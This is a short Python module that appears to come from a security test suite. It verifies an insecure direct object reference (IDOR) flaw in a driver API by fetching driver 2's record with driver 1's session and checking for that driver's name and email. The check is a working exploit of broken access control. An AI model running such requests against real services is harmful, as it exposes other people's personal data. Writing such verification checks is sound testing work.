"""V-09 IDOR (CWE-639) — GET /api/v1/drivers/{id} does not check record ownership."""

from __future__ import annotations

from common import http

VULN_ID = "V-09"
TITLE = "IDOR"


def exploit(ctx):
    resp = http("GET", ctx.url("/api/v1/drivers/2"), headers=ctx.auth("driver"))
    if resp.status == 200:
        data = resp.json() or {}
        if data.get("email") == "carlos.mendoza@example.test":
            return True, (
                f"session of driver 1 (conductor.demo) read driver 2: "
                f"{data.get('fullName')!r} <{data.get('email')}>"
            )
    return False, f"HTTP {resp.status}: {resp.body[:140]}"
